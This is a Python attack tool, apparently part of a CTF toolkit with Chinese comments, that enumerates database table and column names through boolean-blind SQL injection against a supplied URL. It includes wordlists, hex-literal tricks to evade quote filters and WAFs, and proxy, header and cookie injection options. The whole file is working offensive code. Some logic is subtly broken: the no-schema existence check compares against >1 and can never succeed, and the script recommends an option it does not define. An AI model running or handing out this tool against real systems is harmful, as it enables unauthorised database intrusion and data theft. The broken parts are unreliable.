#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
brute_tables.py —— 表名 / 列名"存在性"爆破（布尔盲注）

适用场景：不知道表名或列名，且 information_schema 用不了（被 WAF 拦 / 没权限 / 非 MySQL）。
思路：`select count(*) ... where table_name='候选'` 的结果只会是 1 或 0，
      所以每个候选名**只花 2 个请求**就能判定存在与否。

依赖同目录的 bool_blind.py（复用它的请求引擎、判定器、二分抽取）。

用法：
  # 1) 爆破表名（用内置字典）
  python brute_tables.py --url "http://T/x.php?id=*" --preset gt-id --what table

  # 2) 爆破列名（必须先知道表名）
  python brute_tables.py --url "http://T/x.php?id=*" --preset gt-id --what column --table secrets

  # 3) 用自定义字典（每行一个名字）
  python brute_tables.py --url "http://T/x.php?id=*" --preset gt-id --what table --wordlist my.txt

  # 4) 不用 information_schema，直接猜"能从表里取到数据"（权限受限时用）
  python brute_tables.py --url "http://T/x.php?id=*" --preset gt-id --what table ^
      --no-schema --probe-column flag

  # 5) 限速 / 走代理
  python brute_tables.py --url "..." --preset gt-id --what table --delay 0.1 --proxy http://127.0.0.1:8080

退出码：0 表示至少命中一个；1 表示解析/请求出错；2 表示一个都没命中。
"""
import argparse
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

try:
    import bool_blind as bb
except ImportError:
    sys.exit("[!] 找不到 bool_blind.py，请把本脚本和它放在同一目录")

# --------------------------------------------------------------------------- #
# 内置字典（按 CTF 出现频率排序）
# --------------------------------------------------------------------------- #
DEFAULT_TABLES = """
flag flags Flag FLAG secret secrets secret_flag key keys key_flag
ctf ctf_flag web_flag flag_table flagtable flags_table the_flag
f1ag fl4g flaag fllag flag1 flag2 flag_1 theflag get_flag
answer answers result results data datas info information detail details
admin admins user users member members account accounts
message messages news article articles post posts comment comments
email emails mail mails note notes diary log logs
backup backups bak tmp temp test tests db database sqli inject
hidden treasure hiddens
""".split()

DEFAULT_COLUMNS = """
flag flags Flag FLAG f1ag fl4g secret secrets secret_value secretvalue
value values val content contents data info detail answer key keys
name title text msg message body description remark note
pass password pwd username user uname id uid email mail addr created_at
""".split()


def build_args(argv=None):
    p = argparse.ArgumentParser(
        description="表名/列名存在性爆破（布尔盲注）",
        formatter_class=argparse.RawDescriptionHelpFormatter)
    p.add_argument("--url", required=True, help="目标 URL，用 * 标注入点")
    p.add_argument("--preset", default="gt-id", choices=sorted(bb.PRESETS))
    p.add_argument("--what", default="table", choices=["table", "column"],
                   help="爆破表名还是列名")
    p.add_argument("--table", default=None, help="--what column 时要查的表名")
    p.add_argument("--wordlist", default=None, help="自定义字典文件（每行一个名字）")
    p.add_argument("--schema", default="database()",
                   help="限定库名（默认 database()，可写死成 'ctf'）")
    p.add_argument("--no-schema", action="store_true",
                   help="不用 information_schema，改为尝试直接取数据（权限受限时用）")
    p.add_argument("--probe-column", default="flag",
                   help="配合 --no-schema：用这一列试探表是否可读（默认 flag）")

    g = p.add_argument_group("请求 / 稳定性（与 bool_blind.py 同名参数含义一致）")
    g.add_argument("--threads", type=int, default=4)
    g.add_argument("--delay", type=float, default=0.0)
    g.add_argument("--timeout", type=float, default=10.0)
    g.add_argument("--retries", type=int, default=3)
    g.add_argument("--retry-backoff", type=float, default=0.4)
    g.add_argument("--match", default=None, help="TRUE 响应必须匹配的正则")
    g.add_argument("--probe-true", default=None)
    g.add_argument("--probe-false", default=None)
    g.add_argument("--true-payload", default=None, help="自定义 TRUE 分支模板，含 {q}")
    g.add_argument("--false-payload", default=None, help="自定义 FALSE 分支模板，含 {q}")
    g.add_argument("--no-meta", action="store_true",
                   help="忽略 last_result.json（诊断结论），只用命令行给的参数")
    g.add_argument("--method", default="GET", type=str.upper, choices=["GET", "POST"])
    g.add_argument("--param", default="id")
    g.add_argument("--inject", default="replace",
                   choices=["replace", "append", "cookie", "header"])
    g.add_argument("--post-data", default="")
    g.add_argument("--proxy", default=None)
    g.add_argument("--ignore-env-proxy", action="store_true")
    g.add_argument("--no-redirect", action="store_true")
    g.add_argument("--slow", type=float, default=3.0)
    g.add_argument("--quiet", action="store_true")
    g.add_argument("-H", "--header", action="append", default=[])
    g.add_argument("-b", "--cookie", action="append", default=[])
    return p


def names_from(a):
    if a.wordlist:
        with open(a.wordlist, encoding="utf-8") as f:
            words = [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]
        if not words:
            sys.exit("[!] 字典文件是空的: %s" % a.wordlist)
        return words
    return DEFAULT_TABLES if a.what == "table" else DEFAULT_COLUMNS


def build_condition(a, name):
    """构造"存在性"子查询，返回形如 `(select count(*) ...)>0` 的条件式。

    用 `count(*) > 0` 而不是 `ascii(substr(count(...),...))`：
      * 前者是纯数字比较，MySQL/SQLite/PG 语义完全一致；
      * 后者在 MySQL 里 `ascii(0)` 是 NULL，脚本要额外判空，没必要。
    字面量用 0x... 十六进制写，顺便绕开引号过滤（MySQL 里等价于 'name'）。
    """
    hexed = "0x" + name.encode("utf-8").hex()
    if a.no_schema:
        # 不用 information_schema：直接试着从这个"表名.列名"里取一行
        return ("(select count(*) from (select %s from %s limit 0,1) t)>1"
                % (a.probe_column, name))
    if a.what == "table":
        return ("(select count(*) from information_schema.tables "
                "where table_schema=%s and table_name=%s)>0" % (a.schema, hexed))
    return ("(select count(*) from information_schema.columns "
            "where table_schema=%s and table_name=0x%s and column_name=%s)>0"
            % (a.schema, a.table.encode("utf-8").hex(), hexed))


def exists(ex, cond, stop):
    """问一次条件是否成立（每个候选只花 1~2 个请求）。"""
    return ex.condition(cond, key=("exists", cond)).ask(stop)


def load_meta():
    """读 diag.py 写下的诊断结论（如果有），这样爆破也用同一套 payload 结构。"""
    import json
    path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "last_result.json")
    if not os.path.exists(path):
        return {}
    try:
        with open(path, encoding="utf-8") as f:
            return json.load(f)
    except Exception:  # noqa: BLE001
        return {}


def main(argv=None):
    a = build_args(argv).parse_args(argv)
    bb.setup_console()

    if a.what == "column" and not (a.table or a.no_schema):
        sys.exit("[!] --what column 必须配合 --table 使用")

    meta = {} if a.no_meta else load_meta()
    if not a.true_payload and meta.get("true_payload"):
        a.true_payload = meta["true_payload"]
        a.false_payload = meta.get("false_payload")
        a.probe_true = a.probe_true or meta.get("probe_true")
        a.probe_false = a.probe_false or meta.get("probe_false")
        bb.log("[i] 已套用诊断结论 last_result.json 的 payload 结构：%s"
               % meta.get("shape"))
    if not a.url and meta.get("url"):
        a.url = meta["url"]

    # 复用 bool_blind 的参数体系，避免重复实现
    bb_argv = ["--url", a.url, "--preset", a.preset, "--method", a.method,
               "--param", a.param, "--inject", a.inject,
               "--threads", str(a.threads), "--delay", str(a.delay),
               "--timeout", str(a.timeout), "--retries", str(a.retries),
               "--retry-backoff", str(a.retry_backoff), "--slow", str(a.slow),
               "--quiet", "--expr", "ascii(substr({TARGET},{i},1))>{c}"]
    for flag, val in (("--match", a.match), ("--probe-true", a.probe_true),
                      ("--probe-false", a.probe_false),
                      ("--true-payload", a.true_payload),
                      ("--false-payload", a.false_payload),
                      ("--proxy", a.proxy)):
        if val:
            bb_argv += [flag, val]
    if a.post_data:
        bb_argv += ["--post-data", a.post_data]
    if a.ignore_env_proxy:
        bb_argv.append("--ignore-env-proxy")
    if a.no_redirect:
        bb_argv.append("--no-redirect")
    for h in a.header:
        bb_argv += ["-H", h]
    for c in a.cookie:
        bb_argv += ["-b", c]

    args = bb.parse_args(bb_argv)
    engine = bb.RequestEngine(args)

    bb.log("[*] 目标   : %s %s" % (args.method, args.url))
    bb.log("[*] 模式   : %s（%s）"
           % (a.what, "不用 information_schema" if a.no_schema else "information_schema"))
    if a.what == "column":
        bb.log("[*] 目标表 : %s" % a.table)

    try:
        oracle = bb.Oracle(engine, args)
    except RuntimeError as e:
        bb.log("[!] 初始化失败: %s" % e)
        return 1
    bb.log("[*] 判定   : %s" % oracle.describe())

    bad = oracle.self_check()
    if bad:
        bb.log("[!] 自检不稳定（%d 次异常），先解决判定问题再爆破。"
               "建议加 --match '<TRUE 响应独有字符串>'" % bad)
        return 1
    bb.log("[+] 自检通过")

    words = names_from(a)
    bb.log("[*] 候选 %d 个，每个约 2 个请求（命中即停）" % len(words))

    # 存在性判断只需要"一个条件"，不需要二分：直接问 count(*)>0 的真假
    probe_args = argparse.Namespace(**vars(args))
    probe_args.expr = "({q})"
    ex = bb.Extractor(probe_args, engine, oracle)

    hits, errors = [], []
    stop = bb.Stopwatch(a.timeout * 6)
    for name in words:
        cond = build_condition(a, name)
        try:
            if exists(ex, cond, stop):
                hits.append(name)
                bb.log("  [+] 命中: %s" % name)
        except Exception as e:  # noqa: BLE001
            errors.append("%s: %s" % (name, e))

    bb.log("")
    bb.log("=" * 60)
    if hits:
        bb.log("[+] %s 共命中 %d 个: %s" % (a.what, len(hits), ", ".join(hits)))
    else:
        bb.log("[-] 没有命中。建议：")
        bb.log("    * 扩大字典：--wordlist your.txt")
        bb.log("    * 换模式：--no-schema --probe-column flag")
        bb.log("    * 直接用 --list-tables 全量列出（如果 information_schema 可用）")
    if errors:
        bb.log("[!] %d 个候选请求出错，例如 %s" % (len(errors), errors[0]))
    bb.log("[*] 请求 %d | 错误 %d" % (engine.count, engine.errors))
    bb.log("=" * 60)
    return 0 if hits else 2


if __name__ == "__main__":
    sys.exit(main())
